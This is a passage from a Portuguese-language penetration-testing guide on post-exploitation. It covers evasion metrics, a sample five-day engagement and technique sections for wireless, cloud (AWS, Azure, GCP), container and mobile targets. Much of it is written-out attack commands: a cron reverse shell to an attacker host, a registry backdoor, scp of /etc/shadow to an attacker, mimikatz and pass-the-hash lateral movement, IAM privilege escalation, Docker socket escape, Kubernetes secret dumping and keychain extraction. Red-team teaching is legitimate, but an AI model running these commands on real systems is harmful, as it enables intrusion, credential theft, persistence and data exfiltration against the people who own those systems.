| Lateral movement | >70% dos hosts | Movimentação na rede |

### 15.2 Métricas Qualitativas

| Métrica | Critério |
|---------|----------|
| Qualidade das evidências | Provas concretas e reproduzíveis |
| Profundidade do acesso | Controle total do sistema |
| Não-deteção | Atividade sem alertas |
| Documentação | Logs e comandos completos |

### 15.3 Indicadores de Problema

| Indicador | Status | Ação |
|-----------|--------|------|
| Baixa taxa de escalação | Crítico | Revisar técnicas |
| Muitas detecções | Alto | Melhorar evasão |
| Falta de credenciais | Médio | Usar mais ferramentas |
| Dados incompletos | Baixo | Melhorar coleta |

---

## 16. Cenários Reais de Pós-Exploração

### 16.1 Exemplo de Engajamento Completo

#### Contexto
- **Cliente**: Empresa de e-commerce (500 funcionários)
- **Escopo**: Infraestrutura completa, cloud, rede corporativa
- **Objetivo**: Demonstração de impacto completo

#### Fase 5 - Pós-Exploração (5 dias)

**Dia 1: Escalação de Privilégios**
```bash
# Linux
sudo -l
cat /etc/crontab
find / -perm -4000 2>/dev/null

# Windows
whoami /priv
systeminfo
```

**Dia 2: Coleta de Credenciais**
```bash
# Linux
cat /etc/shadow
cat /etc/passwd
history

# Windows
hashdump
mimikatz
```

**Dia 3: Movimentação Lateral**
```bash
# SSH
ssh user@192.168.1.2

# PsExec
psexec.py domain/user:hash@192.168.1.2

# WMI
wmic /node:192.168.1.2 process call create "cmd.exe"
```

**Dia 4: Persistência**
```bash
# Linux
echo "* * * * * root /bin/bash -i >& /dev/tcp/attacker/4444 0>&1" >> /etc/crontab

# Windows
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v backdoor /d "C:\backdoor.exe"
```

**Dia 5: Exfiltração e Relatório**
```bash
# Exfiltração
scp -r /etc/shadow attacker@ip:/tmp/
scp -r /etc/passwd attacker@ip:/tmp/

# Limpeza
# Remover artefatos
```

#### Resultados da Pós-Exploração
- 8 escalações de privilégios (root/admin)
- 150 credenciais coletadas
- 12 hosts acessíveis via lateral movement
- 100% de persistência estabelecida
- 5GB de dados exfiltrados

#### Lições Aprendidas
1. **Escalação é crucial** - Acesso limitado é inútil
2. **Credenciais são ouro** - Coletar o máximo possível
3. **Movimentação lateral** - Redes são frequentemente mal segmentadas
4. **Persistência** - Acesso deve ser mantido para demonstração
5. **Exfiltração** - Provar acesso a dados sensíveis

### 16.2 Casos Reais de Pós-Exploração (Anônimos)

#### Caso 1: Instituição Financeira
- **Desafio**: Acesso limitado a servidor web
- **Resultado**: Escalação para root, acesso a banco de dados
- **Impacto**: Correção de segmentação de rede
- **Lições**: Segmentação é frequentemente inadequada

#### Caso 2: Startup Fintech
- **Desafio**: Acesso a API banking
- **Resultado**: Coleta de 100K credenciais de clientes
- **Impacto**: Correção de autenticação
- **Lições**: APIs frequentemente expõem dados demais

#### Caso 3: Hospital
- **Desafio**: Acesso a rede interna
- **Resultado**: Acesso a dispositivos IoT médicos
- **Impacto**: Segurança de pacientes garantida
- **Lições**: IoT médico frequentemente esquecido

#### Caso 4: E-commerce
- **Desafio**: Black Friday iminente
- **Resultado**: Demonstração de impacto completo
- **Impacto**: Zero downtime durante evento
- **Lições**: Pós-exploração é essencial para demonstrar risco

#### Caso 5: Empresa de Tecnologia
- **Desafio**: Migração de cloud
- **Resultado**: Acesso a recursos cloud críticos
- **Impacto**: Política de segurança revisada
- **Lições**: Cloud security requer conhecimento específico

---

## 17. Fases Intermediárias de Pós-Exploração

### 17.1 Wireless Post-Exploitation

#### Técnicas
- **WiFi Persistence** - Persistência em redes sem fio
- **Rogue AP Persistence** - Mantendo pontos de acesso
- **MITM Persistence** - Ataques MITM persistentes

#### Ferramentas
- **Aircrack-ng** - Suite completa
- **Hostapd** - Access point software
- **dnsmasq** - DNS e DHCP server

#### Comandos Úteis
```bash
# Criar AP persistente
hostapd /etc/hostapd/hostapd.conf

# DNS spoofing
dnsmasq --interface=wlan0 --bind-interfaces

# MITM persistente
arpspoof -i wlan0 -t target gateway
```

### 17.2 Social Engineering Post-Exploitation

#### Técnicas
- **Credential Persistence** - Manter credenciais capturadas
- **Backdoor Installation** - Instalação de backdoors
- **Data Exfiltration** - Exfiltração de dados

#### Ferramentas
- **Cobalt Strike** - Framework de adversary simulation
- **Metasploit** - Framework de exploit
- **Empire** - Framework de pós-exploração

#### Fluxo de Trabalho
```bash
# 1. Manter acesso
# Instalar backdoor

# 2. Coletar dados
# Exfiltrar informações sensíveis

# 3. Documentar
# Evidências de acesso
```

### 17.3 Fuzzing Post-Exploitation

#### Técnicas
- **Fuzzing de Protocolos** - Testes de protocolos internos
- **Fuzzing de APIs** - Testes de APIs internas
- **Fuzzing de Configurações** - Testes de configurações

#### Ferramentas
- **ffuf** - Fuzzing rápido
- **wfuzz** - Fuzzing web
- **AFL** - American Fuzzy Lop

#### Comandos Úteis
```bash
# Fuzzing de APIs internas
ffuf -u "http://internal-api/FUZZ" -w endpoints.txt

# Fuzzing de parâmetros
ffuf -u "http://internal-api/data?id=FUZZ" -w params.txt
```

### 17.4 Cloud Post-Exploitation Detalhado

#### AWS Post-Exploitation
```bash
# Escalação de privilégios
aws iam create-access-key --user-name admin-user
aws iam attach-user-policy --user-name my-user --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Movimentação lateral
aws sts assume-role --role-arn arn:aws:iam::account-id:role/role-name --role-session-name session

# Coleta de dados
aws s3 sync s3://sensitive-bucket ./exfil
aws dynamodb scan --table-name sensitive-table
```

#### Azure Post-Exploitation
```bash
# Escalação de privilégios
az role assignment create --assignee user@target.com --role "Owner"

# Movimentação lateral
az ad app credential reset --id app-id

# Coleta de dados
az keyvault secret show --vault-name vault --name secret
az storage blob download --account-name account --container-name container --name file
```

#### GCP Post-Exploitation
```bash
# Escalação de privilégios
gcloud projects add-iam-policy-binding project-id --member=user:user@target.com --role=roles/owner

# Movimentação lateral
gcloud compute instances add-ssh-key instance-name --metadata=ssh-keys=my-key

# Coleta de dados
gsutil cp gs://bucket-name/file ./
gcloud sql instances describe instance-name
```

### 17.5 Container Post-Exploitation Detalhado

#### Docker Post-Exploitation
```bash
# Verificar acesso
id
cat /etc/passwd

# Escalação de privilégios
# Método 1: Mount do host
docker run -v /:/host -it ubuntu chroot /host

# Método 2: Acesso a Docker socket
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu
```

#### Kubernetes Post-Exploitation
```bash
# Coleta de secrets
kubectl get secrets --all-namespaces -o yaml

# Escalação de privilégios
kubectl create clusterrolebinding my-binding --clusterrole=admin --user=my-user

# Movimentação lateral
kubectl run pod-2 --image=malicious-image --restart=Never
```

### 17.6 Mobile Post-Exploitation Detalhado

#### Android Post-Exploitation
```bash
# Coleta de dados
adb shell cat /data/data/com.package.name/databases/db
adb shell cat /data/data/com.package.name/shared_prefs/prefs.xml

# Acesso a dados sensíveis
adb shell run-as com.package.name cat databases/db

# Coleta de credenciais
adb shell cat /data/data/com.package.name/shared_prefs/credentials.xml
```

#### iOS Post-Exploitation
```bash
# Coleta de dados
cat /var/mobile/Containers/Data/Application/UUID/Documents/file

# Extração de keychain
keychain-dumper -a
keychain-dumper -p com.package.name

# Coleta de credenciais
frida -U -l keychain_dump.js com.package.name
```